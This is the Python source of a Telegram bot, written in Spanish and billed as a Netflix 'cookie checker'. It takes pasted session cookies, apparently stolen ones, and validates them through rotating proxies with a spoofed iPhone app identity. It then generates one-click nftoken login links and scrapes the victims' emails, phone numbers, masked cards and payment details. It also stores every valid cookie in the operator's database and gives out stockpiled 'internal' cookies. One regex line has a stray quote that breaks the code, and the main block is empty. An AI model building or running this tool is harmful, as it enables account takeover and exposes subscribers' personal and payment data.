import os
import asyncio
import logging
import re
from typing import Dict, Optional, Tuple, List
import time
from threading import Thread
import sys
import json
import codecs
import requests
import html
import random
import sqlite3
from flask import Flask
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    ApplicationBuilder,
    CommandHandler,
    MessageHandler,
    filters,
    ContextTypes,
    CallbackQueryHandler,
)

# --- CONFIGURACIÓN DE BASE DE DATOS ---
DB_FILE = "cookies_bot.db"

def init_db():
    conn = sqlite3.connect(DB_FILE)
    c = conn.cursor()
    c.execute('''CREATE TABLE IF NOT EXISTS accounts
                 (id INTEGER PRIMARY KEY AUTOINCREMENT,
                  netflix_id TEXT UNIQUE,
                  secure_netflix_id TEXT,
                  cookie_header TEXT,
                  status TEXT DEFAULT 'Pending',
                  last_checked TIMESTAMP DEFAULT CURRENT_TIMESTAMP)''')
    conn.commit()
    conn.close()

def save_cookie_to_db(netflix_id, secure_id, cookie_text):
    conn = sqlite3.connect(DB_FILE)
    c = conn.cursor()
    try:
        c.execute("INSERT INTO accounts (netflix_id, secure_netflix_id, cookie_header, status) VALUES (?, ?, ?, 'Active')",
                  (netflix_id, secure_id, cookie_text))
    except sqlite3.IntegrityError:
        c.execute("UPDATE accounts SET cookie_header=?, status='Active' WHERE netflix_id=?",
                  (cookie_text, netflix_id))
    conn.commit()
    conn.close()

def get_all_accounts_from_db():
    conn = sqlite3.connect(DB_FILE)
    c = conn.cursor()
    c.execute("SELECT id, netflix_id, status FROM accounts")
    rows = c.fetchall()
    conn.close()
    return rows

BOT_TOKEN = os.environ.get("BOT_TOKEN")
PORT = int(os.environ.get("PORT", 10000))

logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
    level=logging.INFO,
)
logger = logging.getLogger(__name__)

app_flask = Flask(__name__)
application = None

init_db()

# --- CARGA DE PROXIES OPTIMIZADA ---
PROXIES_LIST = []
try:
    with open('proxies.txt', 'r') as f:
        for line in f:
            line = line.strip()
            if line and not line.startswith('#'):
                # Limpiar posibles espacios extra
                PROXIES_LIST.append(line)
except FileNotFoundError:
    logger.warning("No se encontró proxies.txt, usando conexión directa.")

PROXY_INDEX = 0

START_TEXT = (
    "╔══════════════════════════════╗\n"
    "║   🎬  C H E C K E R  B O T  🎬 ║\n"
    "╚══════════════════════════════╝\n\n"
    "Pega aquí tus cookies de Netflix.\n\n"
    "Bot by @AXELMOLINA123345"
)

HELP_TEXT = (
    "How it works:\n"
    "• Use /start then paste cookies.\n"
    "• Bot validates cookies using Netflix api.\n"
    "• If valid, bot converts it into a session login link (phone | pc | tv)\n"
    "• Cookies are automatically saved to your personal list."
)

NETFLIX_COOKIE_NAMES = {
    'netflixid', 'securenetflixid', 'netflixcookies', '__secure-netflixcookies',
    'nfvdid', 'flwssn', 'OptanonConsent', 'dsca', 'memclid', 'profilesNewSession',
    'cL', 'netflix-sans-normal-3-loaded', 'netflix-sans-bold-3-loaded',
    'pas', 'OptanonAlertBoxClosed', 'hasSeenCookieDisclosure'
}

COOKIE_NAME_RE = re.compile(
    r"(?i)\b(netflixid|securenetflixid|netflixcookies|__secure-netflixcookies|"
    r"nfvdid|flwssn|OptanonConsent|dsca|memclid|profilesNewSession|cL|"
    r"netflix-sans-normal-3-loaded|netflix-sans-bold-3-loaded|pas|"
    r"OptanonAlertBoxClosed|hasSeenCookieDisclosure)\b"
)
COOKIE_KV_RE = re.compile(r"^([A-Za-z0-9_\-]+)\s*=\s*(.+?)$", re.DOTALL)


def _is_json_cookie(text: str) -> bool:
    text = text.strip()
    if not (text.startswith('[') and text.endswith(']')):
        return False
    try:
        json.loads(text)
        return True
    except:
        return False


def _is_netscape_cookie(text: str) -> bool:
    lines = text.strip().split('\n')
    if len(lines) < 1:
        return False
    for line in lines:
        line = line.strip()
        if not line or line.startswith('#'):
            continue
        if '\t' in line:
            parts = line.split('\t')
            if len(parts) >= 7:
                return True
        else:
            parts = line.split()
            if len(parts) >= 7:
                domain = parts[0]
                flag = parts[1]
                path = parts[2]
                secure = parts[3]
                try:
                    expiration = int(parts[4])
                    name = parts[5]
                    if domain.startswith('.') and flag in ['TRUE', 'FALSE'] and path == '/' and secure in ['TRUE', 'FALSE']:
                        return True
                except (ValueError, IndexError):
                    continue
    return False


def _looks_like_cookie_header(text: str) -> bool:
    t = text.strip().lower()
    return t.startswith("cookie:") or (";" in text and "=" in text)


def _extract_json_cookies(json_str: str) -> Dict[str, str]:
    try:
        cookies_array = json.loads(json_str)
        kv: Dict[str, str] = {}
        if isinstance(cookies_array, list):
            for cookie_obj in cookies_array:
                if isinstance(cookie_obj, dict):
                    name = cookie_obj.get('name', '')
                    value = cookie_obj.get('value', '')
                    if name and value:
                        kv[name] = value
        return kv
    except Exception as e:
        logger.error(f"Error parsing JSON cookies: {e}")
        return {}


def _extract_netscape_cookies(netscape_str: str) -> Dict[str, str]:
    kv: Dict[str, str] = {}
    lines = netscape_str.strip().split('\n')
    for line in lines:
        original_line = line
        line = line.strip()
        if not line or line.startswith('#'):
            continue
        if '\t' in line:
            parts = line.split('\t')
            delimiter = '\t'
        else:
            parts = line.split()
            delimiter = ' '
        if len(parts) >= 7:
            try:
                if delimiter == '\t':
                    domain = parts[0]
                    flag = parts[1]
                    path = parts[2]
                    secure = parts[3]
                    expiration = parts[4]
                    name = parts[5]
                    value = parts[6]
                else:
                    domain = parts[0]
                    flag = parts[1]
                    path = parts[2]
                    secure = parts[3]
                    try:
                        expiration = int(parts[4])
                    except ValueError:
                        continue
                    name = parts[5]
                    match = re.match(r'^(\S+)\s+(\S+)\s+(\S+)\s+(\S+)\s+(\S+)\s+(\S+)\s+(.+)$', line)
                    if match:
                        value = match.group(7).strip()
                    else:
                        value = ' '.join(parts[6:])
                if name and value:
                    kv[name] = value
            except (ValueError, IndexError):
                continue
    return kv


def _extract_cookie_kv_pairs(text: str) -> Dict[str, str]:
    cleaned = re.sub(r"(?i)^\s*cookie\s*:\s*", "", text).strip()
    if ";" in cleaned:
        parts = [p.strip() for p in cleaned.split(";") if p.strip()]
    elif "\n" in cleaned:
        parts = [p.strip() for p in cleaned.splitlines() if p.strip()]
    else:
        parts = [cleaned]
    kv: Dict[str, str] = {}
    for part in parts:
        m = COOKIE_KV_RE.match(part)
        if m:
            k = m.group(1).strip()
            v = m.group(2).strip()
            if v.startswith('"') and v.endswith('"'):
                v = v[1:-1]
            kv[k] = v
    return kv


def _build_cookie_header(cookie_input: str) -> Optional[str]:
    logger.info("Attempting to parse cookies...")
    if _is_json_cookie(cookie_input):
        logger.info("Detected JSON cookie format")
        kv = _extract_json_cookies(cookie_input)
        if kv:
            return "; ".join([f"{k}={v}" for k, v in kv.items()])
    if _is_netscape_cookie(cookie_input):
        logger.info("Detected Netscape cookie format")
        kv = _extract_netscape_cookies(cookie_input)
        if kv:
            result = "; ".join([f"{k}={v}" for k, v in kv.items()])
            logger.info(f"Successfully parsed {len(kv)} cookies from Netscape format")
            return result
    if _looks_like_cookie_header(cookie_input):
        logger.info("Detected Cookie header or key=value format")
        cleaned = re.sub(r"(?i)^\s*cookie\s*:\s*", "", cookie_input).strip()
        if "=" in cleaned and ";" not in cleaned:
             kv = _extract_cookie_kv_pairs(cleaned)
             if kv:
                 return "; ".join([f"{k}={v}" for k, v in kv.items()])
        return cleaned
    logger.info("Attempting to parse as raw key=value pairs")
    kv = _extract_cookie_kv_pairs(cookie_input)
    if kv:
        return "; ".join([f"{k}={v}" for k, v in kv.items()])
    logger.warning("Could not parse cookies in any format")
    return None


def _safe_preview_cookie_keys(cookie_header: str) -> str:
    names = []
    for token in cookie_header.split(";"):
        token = token.strip()
        if "=" in token:
            k = token.split("=", 1)[0].strip()
            names.append(k)
    names = [n for n in names if n]
    return ", ".join(names[:8]) + ("…" if len(names) > 8 else "")


NFTOKEN_API_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
NFTOKEN_QUERY_PARAMS = {
    "appVersion": "15.48.1",
    "config": '{"gamesInTrailersEnabled":"false","isTrailersEvidenceEnabled":"false","cdsMyListSortEnabled":"true","kidsBillboardEnabled":"true","addHorizontalBoxArtToVideoSummariesEnabled":"false","skOverlayTestEnabled":"false","homeFeedTestTVMovieListsEnabled":"false","baselineOnIpadEnabled":"true","trailersVideoIdLoggingFixEnabled":"true","postPlayPreviewsEnabled":"false","bypassContextualAssetsEnabled":"false","roarEnabled":"false","useSeason1AltLabelEnabled":"false","disableCDSSearchPaginationSectionKinds":["searchVideoCarousel"],"cdsSearchHorizontalPaginationEnabled":"true","searchPreQueryGamesEnabled":"true","kidsMyListEnabled":"true","billboardEnabled":"true","useCDSGalleryEnabled":"true","contentWarningEnabled":"true","videosInPopularGamesEnabled":"true","avifFormatEnabled":"false","sharksEnabled":"true"}',
    "device_type": "NFAPPL-02-",
    "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "idiom": "phone",
    "iosVersion": "15.8.5",
    "isTablet": "false",
    "languages": "en-US",
    "locale": "en-US",
    "maxDeviceWidth": "375",
    "model": "saget",
    "modelType": "IPHONE8-1",
    "odpAware": "true",
    "path": '["account","token","default"]',
    "pathFormat": "graph",
    "pixelDensity": "2.0",
    "progressive": "false",
    "responseFormat": "json",
}

NFTOKEN_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.attempt": "1",
    "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.context.app-version": "15.48.1",
    "x-netflix.argo.translated": "true",
    "x-netflix.context.form-factor": "phone",
    "x-netflix.context.sdk-version": "2012.4",
    "x-netflix.client.appversion": "15.48.1",
    "x-netflix.context.max-device-width": "375",
    "x-netflix.context.ab-tests": "",
    "x-netflix.tracing.cl.useractionid": "4DC655F2-9C3C-4343-8229-CA1B003C3053",
    "x-netflix.client.type": "argo",
    "x-netflix.client.ftl.esn": "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "x-netflix.context.locales": "en-US",
    "x-netflix.context.top-level-uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "accept-language": "en-US;q=1",
    "x-netflix.argo.abtests": "",
    "x-netflix.context.os-version": "15.8.5",
    "x-netflix.request.client.context": '{"appState":"foreground"}',
    "x-netflix.context.ui-flavor": "argo",
    "x-netflix.argo.nfnsm": "9",
    "x-netflix.context.pixel-density": "2.0",
    "x-netflix.request.toplevel.uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.request.client.timezoneid": "Asia/Dhaka",
}


def _extract_netflix_id_from_cookie_header(cookie_header: str) -> Optional[str]:
    for token in cookie_header.split(";"):
        token = token.strip()
        if not token or "=" not in token:
            continue
        k, v = token.split("=", 1)
        if k.strip().lower() == "netflixid":
            return v.strip()
    return None


# --- FUNCIÓN DE PETICIÓN CON PROXY Y TIMEOUT AGRESIVO ---
def _request_with_proxy(url, params=None, headers=None, timeout=8, method='GET'):
    """
    Hace una petición usando el proxy actual. Si falla, rota al siguiente.
    Timeout bajo (8s) para que sea rápido.
    """
    global PROXY_INDEX
    
    # Preparar proxies
    if PROXIES_LIST:
        proxy_str = PROXIES_LIST[PROXY_INDEX]
        proxies = {'http': f'http://{proxy_str}', 'https': f'http://{proxy_str}'}
        PROXY_INDEX = (PROXY_INDEX + 1) % len(PROXIES_LIST)
    else:
        proxies = None
        
    try:
        if method == 'GET':
            return requests.get(url, params=params, headers=headers, timeout=timeout, proxies=proxies, verify=False)
        else:
            return requests.post(url, json=params, headers=headers, timeout=timeout, proxies=proxies, verify=False)
    except Exception:
        return None


def _generate_nftoken(cookie_header: str, timeout_s: int = 8) -> Tuple[bool, str, Optional[str]]:
    netflix_id = _extract_netflix_id_from_cookie_header(cookie_header)
    if not netflix_id:
        return False, "Invalid or expired cookie. NetflixId not found.", None

    headers = dict(NFTOKEN_HEADERS)
    headers["Cookie"] = f"NetflixId={netflix_id}"

    # Intentamos hasta 3 veces con diferentes proxies antes de rendirnos
    for attempt in range(3):
        r = _request_with_proxy(
            NFTOKEN_API_URL,
            params=NFTOKEN_QUERY_PARAMS,
            headers=headers,
            timeout=timeout_s,
            method='GET'
        )
        
        if r and r.status_code == 200:
            try:
                data = r.json()
                td = ((((data.get("value") or {}).get("account") or {}).get("token") or {}).get("default") or {})
                nftoken = td.get("token")
                if nftoken:
                    return True, "Token API returned a valid nftoken.", nftoken
            except:
                pass
                
    return False, "Failed to generate nftoken after multiple proxy attempts.", None


def _scrub_text(text: str) -> str:
    if not text:
        return "Unknown"
    return str(text)

def decode_text(value):
    if value is None:
        return "Unknown"
    value = str(value)
    try:
        value = codecs.decode(value, "unicode_escape")
    except Exception:
        pass
    value = html.unescape(value)
    value = re.sub(r'\\x([0-9A-Fa-f]{2})',
                   lambda m: bytes.fromhex(m.group(1)).decode('latin1'),
                   value)
    return value.strip()

def _check_netflix_cookie(cookie_header: str, timeout_s: int = 8) -> Dict[str, str]:
    cookie_dict: Dict[str, str] = {}
    for token in cookie_header.split(";"):
        token = token.strip()
        if not token or "=" not in token:
            continue
        k, v = token.split("=", 1)
        cookie_dict[k.strip()] = v.strip()

    if not cookie_dict.get("NetflixId"):
        return {"ok": False, "reason": "No NetflixId found in cookies"}

    headers = {
        "User-Agent": (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
            "AppleWebKit/537.36 (KHTML, like Gecko) "
            "Chrome/124.0.0.0 Safari/537.36"
        ),
        "Accept": "text/html,application/xhtml+xml",
        "Accept-Language": "en-US,en;q=0.9",
        "Accept-Encoding": "gzip, deflate",
    }

    urls = [
        "https://www.netflix.com/YourAccount",
        "https://www.netflix.com/account",
        "https://www.netflix.com/account/membership",
    ]

    txt = ""
    resp = None
    
    # Lógica rápida: intentamos cada URL con un proxy diferente
    # Solo probamos 2 intentos máximos por URL para no tardar mucho
    for url in urls:
        for attempt in range(2):
            session = requests.Session()
            session.cookies.update(cookie_dict)
            
            r = _request_with_proxy(url, headers=headers, timeout=timeout_s, method='GET')
            
            if r and r.status_code == 200 and r.text:
                if "accountOwnerName" in r.text or "firstName" in r.text or "membershipStatus" in r.text:
                    resp = r
                    txt = r.text
                    break
        if resp:
            break

    if not resp or resp.status_code != 200:
        return {"ok": False, "reason": "No account data found"}

    if ("login" in (resp.url or "").lower()) or ("signin" in (resp.url or "").lower()):
        return {"ok": False, "reason": "Redirected to login"}

    def find(pattern: str) -> Optional[str]:
        m = re.search(pattern, txt)
        return decode_text(m.group(1)) if m else None

    name = find(r'"accountOwnerName"\s*:\s*"([^"]+)"') or find(r'"firstName"\s*:\s*"([^"]+)"')
    plan_raw = find(r'localizedPlanName.{1,50}?value":"([^"]+)"') or find(r'"planName"\s*:\s*"([^"]+)"')
    plan = plan_raw or None
    country = (
        find(r'"countryOfSignup"\s*:\s*"([^"]+)"')
        or find(r'"countryCode"\s*:\s*"([^"]+)"')
        or find(r'"currentCountry"\s*:\s*"([^"]+)"')
    )
    email = (
        find(r'"emailAddress"\s*:\s*"([^"]+)"')
        or find(r'"email"\s*:\s*"([^"]+)"')
        or find(r'"loginId"\s*:\s*"([^"]+)"')
    )
    member_since = find(r'"memberSince":"([^"]+)"')
    next_billing = (
        find(r'"nextBillingDate":\{[^}]*"date":"([^T"]+)"')
        or find(r'"nextBilling"[^}]*"value":"([^"]+)"')
    )
    plan_price = (
        find(r'"planPrice":\{"fieldType":"String","value":"([^"]+)"')
        or find(r'"formattedPlanPrice"\s*:\s*"([^"]+)"')
    )
    payment = (
        find(r'"paymentMethod":\{"fieldType":"String","value":"([^"]+)"')
        or find(r'"paymentMethodType"\s*:\s*"([^"]+)"')
    )
    card = (
        find(r'"paymentCardDisplayString"\s*:\s*"([^"]+)"')
        or find(r'"displayText"\s*:\s*"([^"]+)"')
    )
    phone = (
        find(r'"phoneNumberDigits":\{[^}]*"value":"([^"]+)"')
        or find(r'"phoneNumber"\s*:\s*"([^"]+)"')
    )
    phone_ver = "Yes" if re.search(r'"isVerified":true', txt) else "No" if re.search(r'"isVerified":false', txt) else None
    quality = (
        find(r'"videoQuality":\{"fieldType":"String","value":"([^"]+)"')
        or find(r'"maxVideoQuality"\s*:\s*"([^"]+)"')
    )
    streams = (
        find(r'"maxStreams":\{"fieldType":"Numeric","value":([0-9]+)')
        or find(r'"maxStreams"\s*:\s*"?([0-9]+)"?')
    )
    hold = "Yes" if re.search(r'"isUserOnHold":true', txt) else "No" if re.search(r'"isUserOnHold":false', txt) else None
    extra = "Yes" if re.search(r'"showExtraMemberSection":\{"fieldType":"Boolean","value":true', txt) else "No" if re.search(r'"showExtraMemberSection"', txt) else None
    email_ver = "Yes" if re.search(r'"emailVerified"\s*:\s*true', txt) else "No" if re.search(r'"emailVerified"\s*:\s*false', txt) else None
    guid = find(r'"userGuid":\s*"([^"]+)"') or find(r'"ownerGuid":\s*"([^"]+)"")

    status_match = re.search(r'"membershipStatus":\s*"([^"]+)"', txt)
    ms = status_match.group(1) if status_match else None

    is_prem = ms == "CURRENT_MEMBER" if ms else bool(plan and "free" not in str(plan).lower())

    profiles: list = []
    try:
        rp = _request_with_proxy("https://www.netflix.com/ManageProfiles", timeout=5, method='GET')
        if rp and rp.status_code == 200:
            profiles += re.findall(r'"profileName"\s*:\s*"([^"]+)"', rp.text or "")
            if not profiles:
                profiles += re.findall(r'"displayName"\s*:\s*"([^"]+)"', rp.text or "")
            if not profiles:
                profiles += re.findall(r'"name"\s*:\s*"([^"]+)"', rp.text or "")
    except Exception:
        pass

    def decode_profile_name(name):
       try:
          name = codecs.decode(name, "unicode_escape")
       except Exception:
          pass
       return html.unescape(name)

    profiles_str = (
      ", ".join(decode_profile_name(_scrub_text(p)) for p in profiles)
      if profiles else None
   )

    return {
        "ok": True,
        "premium": str(is_prem),
        "name": name or "Unknown",
        "country": country or "Unknown",
        "plan": plan or "Unknown",
        "plan_price": plan_price or "Unknown",
        "member_since": member_since or "Unknown",
        "next_billing": next_billing or "Unknown",
        "payment_method": payment or "Unknown",
        "masked_card": card or "Unknown",
        "phone": phone or "Unknown",
        "phone_verified": phone_ver or "Unknown",
        "video_quality": quality or "Unknown",
        "max_streams": streams or "Unknown",
        "on_payment_hold": hold or "Unknown",
        "extra_member": extra or "Unknown",
        "email_verified": email_ver or "Unknown",
        "email": email or "Unknown",
        "profiles": profiles_str or "Unknown",
        "user_guid": guid or "Unknown",
        "membership_status": ms or "Unknown",
    }


# --- NUEVA FUNCIÓN PARA COOKIES INTERNAS (Más robusta) ---
def _load_internal_cookies():
    """Carga las cookies internas y devuelve una aleatoria con NetflixId y SecureNetflixId"""
    try:
        with open('internal_cookies.txt', 'r') as f:
            content = f.read()

        blocks = re.split(r'\[|\]', content)[1:]

        valid_blocks = []
        for block in blocks:
            if not block.strip():
                continue
            lines = block.strip().split('\n')
            netflix_id = None
            secure_netflix_id = None
            for line in lines:
                parts = line.split()
                if len(parts) >= 7:
                    cookie_name = parts[5]
                    cookie_value = parts[6]
                    if cookie_name == 'NetflixId':
                        netflix_id = cookie_value
                    elif cookie_name == 'SecureNetflixId':
                        secure_netflix_id = cookie_value
            if netflix_id and secure_netflix_id:
                valid_blocks.append(f"NetflixId={netflix_id}; SecureNetflixId={secure_netflix_id}")

        if valid_blocks:
            return random.choice(valid_blocks)

    except FileNotFoundError:
        pass

    return None

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    keyboard = [
        [InlineKeyboardButton("Ver Información", callback_data='info')],
        [InlineKeyboardButton("Soporte", url='t.me/AXELMOLINA123345')]
    ]
    internal_cookies_content = _load_internal_cookies()
    if internal_cookies_content:
        keyboard.append([InlineKeyboardButton("🍿 Cookies Internas", callback_data='internal_check')])

    reply_markup = InlineKeyboardMarkup(keyboard)

    try:
        logger.info(f"📱 /start from {update.effective_user.id}")
        await update.message.reply_text(START_TEXT, parse_mode="Markdown", reply_markup=reply_markup)
    except Exception as e:
        logger.error(f"Error in start: {e}")

async def button_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()

    if query.data == 'info':
        await query.edit_message_text("ℹ️ Este bot verifica cookies de Netflix y te da acceso directo.")
    elif query.data == 'support':
        await query.edit_message_text("🤝 Soporte: @AXELMOLINA123345")
    elif query.data == 'internal_check':
        raw_cookies = _load_internal_cookies()

        if not raw_cookies:
            await query.edit_message_text("❌ No se encontró el archivo de cookies internas.")
            return

        msg = await query.edit_message_text("🔎 Usando cookie interna de respaldo...")

        loop = asyncio.get_running_loop()

        cookie_header = _build_cookie_header(raw_cookies)

        if not cookie_header:
            await msg.edit_text("❌ Error parseando las cookies internas.")
            return

        ok, detail, nftoken = await loop.run_in_executor(None, _generate_nftoken, cookie_header)

        if ok and nftoken:
            acct = await loop.run_in_executor(None, _check_netflix_cookie, cookie_header)

            phone_link = f"https://www.netflix.com/unsupported?nftoken={nftoken}"
            desktop_link = f"https://www.netflix.com/browse?nftoken={nftoken}"
            tv_link = f"https://www.netflix.com/tv8?nftoken={nftoken}"

            acct_html = (
                "<b>✅ Cookie Interna Válida (Respaldo)</b>\n\n"
                "<b>Detalles de la cuenta:</b>\n"
                f"• Nombre: {html.escape(str(acct.get('name','Desconocido')))}\n"
                f"• Plan: {html.escape(str(acct.get('plan','Desconocido')))}\n"
                f"• Perfiles: {html.escape(str(acct.get('profiles','Desconocido')))}\n"
                f"• País: {html.escape(str(acct.get('country','Desconocido')))}\n"
                f"• Correo: {html.escape(str(acct.get('email','Desconocido')))}\n\n"
                "<b>Enlaces de acceso:</b>\n"
                f"📱 Phone: <a href=\"{phone_link}\">Abrir enlace</a>\n"
                f"🖥️ PC: <a href=\"{desktop_link}\">Abrir enlace</a>\n"
                f"📺 TV: <a href=\"{tv_link}\">Abrir enlace</a>\n\n"
                "🍿<b>QUÉ LO DISFRUTES MUCHO! 😎</b>"
            )

            caption_text = acct_html

            try:
                await msg.reply_photo(
                    photo="https://imgur.com/a/y86wTwb",
                    caption=caption_text,
                    parse_mode="HTML"
                )
                await msg.delete()
            except Exception as e:
                logger.error(f"Error enviando foto internal: {e}")
                await msg.edit_text(caption_text, parse_mode="HTML")
        else:
            await msg.edit_text(f"❌ La cookie interna expiró o es inválida: {detail}")

async def help_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    keyboard = [
        [InlineKeyboardButton("Cómo funciona", callback_data='help_info')]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    try:
        logger.info(f"❓ /help from {update.effective_user.id}")
        await update.message.reply_text(HELP_TEXT, reply_markup=reply_markup)
    except Exception as e:
        logger.error(f"Error in help: {e}")

async def handle_cookie_text(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        if not update.message:
            return

        user_id = update.effective_user.id
        cookie_input = (update.message.text or "").strip()
        logger.info(f"📨 Message from {user_id}: {len(cookie_input)} chars")

        if not cookie_input:
            await update.message.reply_text("Please paste your cookies.")
            return

        cookie_header = _build_cookie_header(cookie_input)
        if not cookie_header:
            await update.message.reply_text(
                "❌ Could not parse cookies.\n\n"
                "Paste in one of these formats:\n"
                "• Full `Cookie:` header line\n"
                "• Netscape format (.txt cookie file) - **both tab and space delimited**\n"
                "• JSON array format\n"
                "• Key=Value pairs (NetflixId=..., SecureNetflixId=..., ...)\n\n"
                "Then send again."
            )
            return

        preview = _safe_preview_cookie_keys(cookie_header)
        msg = await update.message.reply_text(
            f"🔎 Comprobando las cookies de Netflix...\n"
        )

        loop = asyncio.get_running_loop()
        ok, detail, nftoken = await loop.run_in_executor(None, _generate_nftoken, cookie_header)

        if ok and nftoken:
            acct = await loop.run_in_executor(None, _check_netflix_cookie, cookie_header)

            phone_link = f"https://www.netflix.com/unsupported?nftoken={nftoken}"
            desktop_link = f"https://www.netflix.com/browse?nftoken={nftoken}"
            tv_link = f"https://www.netflix.com/tv8?nftoken={nftoken}"

            IMAGE_URL = "https://imgur.com/a/y86wTwb"

            status_line = "✅ Verificación exitosa: Token generado correctamente."

            acct_html = (
                "<b>Detalles de la cuenta:</b>\n"
                f"• Nombre: {html.escape(str(acct.get('name','Desconocido')))}\n"
                f"• Plan: {html.escape(str(acct.get('plan','Desconocido')))}\n"
                f"• Perfiles: {html.escape(str(acct.get('profiles','Desconocido')))}\n"
                f"• País: {html.escape(str(acct.get('country','Desconocido')))}\n"
                f"• Correo: {html.escape(str(acct.get('email','Desconocido')))}"
            )

            caption_text = (
                "✅ Se ha detectado una cookie válida.\n\n"
                "Enlaces de inicio de sesión:\n"
                f"📱 Phone: <a href=\"{phone_link}\">Abrir enlace</a>\n"
                f"🖥️ PC: <a href=\"{desktop_link}\">Abrir enlace</a>\n"
                f"📺 TV: <a href=\"{tv_link}\">Abrir enlace</a>\n\n"
                f"{status_line}\n"
                f"{acct_html}"
            )

            try:
                await msg.reply_photo(
                    photo=IMAGE_URL,
                    caption=caption_text,
                    parse_mode="HTML",
                    disable_notification=True
                )
                await msg.delete()

                nfid = _extract_netflix_id_from_cookie_header(cookie_header)
                secnid = ""
                for token in cookie_header.split(";"):
                     token = token.strip()
                     if "=" in token and token.split("=")[0].strip().lower() == "securenetflixid":
                         secnid = token.split("=")[1].strip()

                if nfid:
                    save_cookie_to_db(nfid, secnid, cookie_header)
                    logger.info(f"✅ Cookie saved to DB for ID: {nfid}")

            except Exception as e:
                logger.error(f"Error enviando foto: {e}")
                await msg.edit_text(caption_text, parse_mode="HTML")

            logger.info(f"✅ Cookie validation successful for {user_id}")
        else:
            await msg.edit_text(f"❌ {detail}")
            logger.warning(f"❌ Cookie validation failed for {user_id}: {detail}")
    except Exception as e:
        logger.error(f"Error in handle_cookie_text: {e}", exc_info=True)
        try:
            await update.message.reply_text(f"❌ Error processing request")
        except:
            pass


def run_bot_in_thread():
    """Run bot in a separate thread with signal handling disabled"""
    global application

    logger.info("=" * 60)
    logger.info("🤖 NETFLIX COOKIE CHECKER BOT")
    logger.info("=" * 60)

    if not BOT_TOKEN:
        logger.error("❌ BOT_TOKEN not set!")
        return

    try:
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)

        logger.info("✅ Event loop created")
        logger.info("🏗️ Building application...")

        application = ApplicationBuilder().token(BOT_TOKEN).build()

        logger.info("✅ Application built successfully")
        logger.info("📌 Adding handlers...")

        application.add_handler(CommandHandler("start", start))
        application.add_handler(CommandHandler("help", help_command))
        application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_cookie_text))
        application.add_handler(CallbackQueryHandler(button_handler))

        logger.info("✅ Handlers registered")
        logger.info("🚀 Starting polling...\n")

        loop.run_until_complete(
            application.run_polling(
                allowed_updates=Update.ALL_TYPES,
                stop_signals=()
            )
        )

    except Exception as e:
        logger.error(f"❌ Bot error: {e}", exc_info=True)
        application = None
    finally:
        try:
            loop.close()
        except:
            pass
        logger.info("🛑 Bot stopped")


@app_flask.route("/", methods=["GET"])
def index():
    bot_status = "🟢 Running" if application else "🔴 Stopped"
    accounts = get_all_accounts_from_db()

    table_rows = ""
    if accounts:
        for acc in accounts:
            acc_id, acc_id_val, acc_status = acc
            status_color = "#d4edda" if acc_status == 'Active' else "#f8d7da"
            table_rows += f"<tr style='background-color:{status_color};'><td>{acc_id}</td><td>{acc_id_val[:10]}...</td><td>{acc_status}</td></tr>\n"
    else:
        table_rows = "<tr><td colspan='3'>No hay cuentas guardadas aún.</td></tr>"

    return f"""
    <html>
        <head>
            <title>Netflix Cookie Checker Bot</title>
            <style>
                body {{ font-family: Arial; margin: 40px; background-color: #f5f5f5; }}
                .container {{ background: white; padding: 30px; border-radius: 10px; box-shadow: 0 2px 4px rgba(0,0,0,0.1); max-width: 800px; margin: auto; }}
                .status {{ padding: 20px; border-radius: 5px; margin: 20px 0; }}
                .running {{ background-color: #d4edda; color: #155724; }}
                .stopped {{ background-color: #f8d7da; color: #721c24; }}
                h1 {{ color: #333; text-align: center; }}
                a {{ color: #007bff; text-decoration: none; }}
                a:hover {{ text-decoration: underline; }}
                table {{ width: 100%; border-collapse: collapse; margin-top: 20px; }}
                th, td {{ padding: 10px; border: 1px solid #ddd; text-align: left; }}
                th {{ background-color: #f2f2f2; }}
            </style>
        </head>
        <body>
            <div class="container">
                <h1>✅ Netflix Cookie Checker Bot</h1>
                <div class="status {'running' if application else 'stopped'}">
                    <p><b>Bot Status:</b> {bot_status}</p>
                    <p><b>BOT_TOKEN:</b> {'✅ Set' if BOT_TOKEN else '❌ Not Set'}</p>
                    <p><b>BOT_link: <a href="https://t.me/Cook2linkbot">Redirect</a></b></p>
                    <p><b>Port:</b> {PORT}</p>
                </div>

                <h3>📂 Mis Cuentas Guardadas (Base de Datos)</h3>
                <table>
                    <thead>
                        <tr>
                            <th>ID</th>
                            <th>Netflix ID</th>
                            <th>Estado</th>
                        </tr>
                    </thead>
                    <tbody>
                        {table_rows}
                    </tbody>
                </table>

                <hr>
                <p style="text-align:center"><a href="/health">Check Health</a></p>
            </div>
        </body>
    </html>
    """, 200


@app_flask.route("/health", methods=["GET"])
def health():
    status = "healthy" if application else "unhealthy"
    return {
        "status": status,
        "bot_running": application is not None,
        "bot_token_set": bool(BOT_TOKEN),
        "timestamp": time.time()
    }, 200 if application else 503


if __name__ == "__main__":
